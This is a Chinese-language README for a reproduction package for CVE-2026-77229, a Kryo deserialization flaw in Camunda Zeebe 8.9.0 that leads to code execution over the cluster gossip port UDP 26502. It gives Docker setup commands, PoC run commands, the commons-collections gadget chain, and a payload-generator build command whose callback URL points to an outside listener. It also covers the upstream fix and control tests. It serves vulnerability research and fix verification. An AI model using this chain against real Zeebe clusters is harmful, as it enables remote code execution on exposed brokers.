# CVE-2026-77229 —— Camunda Zeebe 8.9.0 集群传输 Kryo 反序列化（一键复现）

本目录是 CVE-2026-77229 的可复现交付：官方 Camunda Zeebe 8.9.0 单机 broker 镜像（tar 交付物）+
PoC + 抓包证据 + 报告 + 交付契约 `MANIFEST.json`。

- 结论：**PASS**（`repro-verify.sh` 动态验证：`REPRO_VERIFY: PASS`）
- 漏洞一句话：Zeebe 8.9.0 的 `Namespaces.BASIC` 把 map entry 类型（Guava 33.5.0 下为
  `java.util.AbstractMap$SimpleImmutableEntry`）注册为 Kryo 的 `JavaSerializer`。`JavaSerializer`
  委托 `java.io.ObjectInputStream`，无视 `setRegistrationRequired(true)` 的注册白名单，因此 SWIM
  gossip（UDP 26502）/集群事件/unicast/Raft 路径上嵌套在 map entry 里的任意对象图都会被还原；配合
  镜像内置的 commons-collections 3.1-RC1（`commons-collections-20040616.jar`）可致 broker 进程代码执行。

## 交付物

| 路径 | 说明 |
|---|---|
| `*.tar`（项目根，MANIFEST 已登记 sha256/bytes） | 交付镜像（`<image_prefix>/camunda:8.9.0`，即官方 `camunda/zeebe:8.9.0` 原样重打标签） |
| `poc/cve-2026-77229.py` | PoC（UDP 26502 攻击帧 + 宿主 HTTP 回调监听，末行 `REPRO_VERDICT: PASS`） |
| `evidence/CVE-2026-77229.pcap` | 本次验证运行的真实抓包（9 帧，含 nonce） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和与抓包溯源 |
| `REPORT-CVE-2026-77229.md` | 完整报告（环境、步骤、证据、对照、边界） |
| `docs/CVE-2026-77229-nvd-candidates.md` | 关键词扩展候选（NVD / CVE.org） |
| `MANIFEST.json` | 交付契约（image digest、CVE 条目、pcap sha256/帧数/nonce） |

## 一键启动（加载 tar 后起环境）

```bash
docker load -i <交付的 tar>
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':8\.9\.0$' | head -1)
docker rm -f camunda-8.9.0-repro 2>/dev/null

docker run -d --name camunda-8.9.0-repro \
  --add-host=host.docker.internal:host-gateway \
  -p 127.0.0.1:26501:26501 \
  -p 127.0.0.1:26502:26502 \
  -p 127.0.0.1:26502:26502/udp \
  "$IMG"

# 等 broker 绑定 26502/udp（约 2-6 秒）
for i in $(seq 1 30); do
  docker logs camunda-8.9.0-repro 2>&1 | grep -q "Started plaintext unicast service" && break
  sleep 1
done
docker logs camunda-8.9.0-repro 2>&1 | grep -m1 "Started plaintext unicast service"
```

也可从上游镜像自建（无需改任何文件，仅打标签）：

```bash
docker pull <mirror>/camunda/zeebe:8.9.0
docker tag <mirror>/camunda/zeebe:8.9.0 <image_prefix>/camunda:8.9.0
```

要求：Docker（Linux bridge 默认 `host.docker.internal` 通过 `--add-host ...:host-gateway` 指向
docker0 网关 172.17.0.1）；宿主 18080/tcp 空闲（PoC 的 HTTP 回调监听）。默认集群名
`zeebe-cluster`（preamble = `"zeebe-cluster".hashCode() = -345052022`）。

## 运行 PoC

```bash
# 方式 A：使用 vul 复现工具链（自动抓包 + nonce 绑定 + 回写 MANIFEST）
bash <vul-kit>/scripts/repro-verify.sh poc/cve-2026-77229.py \
  --target 127.0.0.1:26502 --cve CVE-2026-77229 \
  --capture-filter "udp port 26502" --update-manifest --project .

# 方式 B：手工跑（PoC 自带宿主 18080 回调监听）
REPRO_NONCE=RV-manual000000000000000001 python3 poc/cve-2026-77229.py --target 127.0.0.1:26502
```

预期末行（退出码 0）：

```
REPRO_VERDICT: PASS Zeebe 8.9.0 broker deserialized crafted SWIM gossip msg via Namespaces.BASIC SimpleImmutableEntry/JavaSerializer and executed CC 3.1-RC1 gadget: HTTP GET /RV-... from 172.17.0.2 (Java/21.0.10), nonce=RV-...
```

PoC 内含 3 个判定点（全过才 PASS）：

1. **对照 1**：同帧但 cluster preamble=0 → broker 丢弃（日志 WARN `outside of the cluster`），无回连；
2. **对照 2**：合法 SWIM gossip 帧、普通 `SimpleImmutableEntry("a","b")`（无 gadget，198 字节）→ 无回连；
3. **触发**：正确 preamble + gadget 帧（1461 字节，内嵌 `REPRO_NONCE`）→ broker JVM 执行 gadget 链
   `HashSet.readObject → TiedMapEntry.hashCode → LazyMap.get → ChainedTransformer →
   URI.create(url).toURL().openStream()`，向宿主 `18080` 发 `GET /<nonce>`（源 IP 为 broker 容器，
   UA 为 `Java/21.0.10`）。

## 清理

```bash
docker rm -f camunda-8.9.0-repro
```

## 安全提示

- 26502/udp 是 broker 集群 internal API，**默认明文且无认证**。本目录的启动命令只把它发布到
  `127.0.0.1`；**严禁**把 26502（或 26501/8080）暴露到公网或不可信网络。
- 这是漏洞复现环境（固定 8.9.0 版本），仅用于授权测试/研究；不要作为生产部署。

## 修复对照（非交付，仅说明如何验证修复有效）

- 上游修复提交 `ddff64a6a5c52ebffe2333ab359363fac6034f57`（PR #61280）：`Namespaces.BASIC` 改用
  `SimpleImmutableEntrySerializer`（key/value 走 `Kryo#writeClassAndObject`，保持注册白名单），
  不再把 `JavaSerializer` 注册进命名空间。
- 本次对照做法：把该提交的 `Namespaces.java` 与新增 `SimpleImmutableEntrySerializer.java` 用 8.9.0
  发行版 jar 编译后打进 `zeebe-atomix-utils-8.9.0.jar`，替换进同一镜像得到非交付对照镜像；同一 PoC
  打过去无回连（`REPRO_VERDICT: FAIL`），代码级解码得到
  `KryoException: Encountered unregistered class ID: 13994`。详见 `REPORT-CVE-2026-77229.md` §6。

## 构建期材料（非交付，归档在交付目录之外）

交付目录按契约只保留 POC/PCAP/文档/清单/镜像 tar；构建与验证材料放在工作目录（未删除，可复核）：

- `/home/wsl/chat/camunda_8.9.0_work/exploit/PayloadGen.java`：攻击帧生成器（用 8.9.0 发行版真实
  jar 构建 SWIM/unicast 命名空间、生成 Kryo 帧，内嵌 commons-collections 3.1-RC1 gadget）；
  编译/运行：`docker run --rm -v /home/wsl/chat/camunda_8.9.0_work:/w -w /w/exploit --entrypoint bash \
  eclipse-temurin:21-jdk -c 'javac -cp "/w/zeebe-dist/usr/local/zeebe/lib/*" PayloadGen.java && \
  java --add-opens java.base/java.util=ALL-UNNAMED -cp ".:/w/zeebe-dist/usr/local/zeebe/lib/*" \
  PayloadGen zeebe-cluster "http://host.docker.internal:18080/RV-000000000000000000000000000000" payload_trigger.bin'`
- `/home/wsl/chat/camunda_8.9.0_work/exploit/FixedCheck.java`：原版 jar 与修复 jar 解码对照；
- `/home/wsl/chat/camunda_8.9.0_work/exploit/control/`：修复对照镜像的 `Dockerfile` 与打补丁后的
  `zeebe-atomix-utils-8.9.0.jar`（`fixed-src/` 为修复提交的 `Namespaces.java` +
  `SimpleImmutableEntrySerializer.java`）；
- `/home/wsl/chat/camunda_8.9.0_build/work/nvd-search-CVE-2026-77229.json`：扩展检索原始结果（由
  `clean-delivery.sh` 归档）。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-77229 | PASS | 9 | evidence/CVE-2026-77229.pcap | poc/cve-2026-77229.py | REPORT-CVE-2026-77229.md | Zeebe 8.9.0 broker deserialized crafted SWIM gossip msg via Namespaces.BASIC SimpleImmutableEntry/JavaSerializer and executed CC 3.1-RC1 gadget: HTTP GET /RV-58bb72cfe0909818e7457ce7000000 from 172.17.0.2 (Java/21.0.10), nonce=RV-58bb72cfe0909818e7457ce7 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
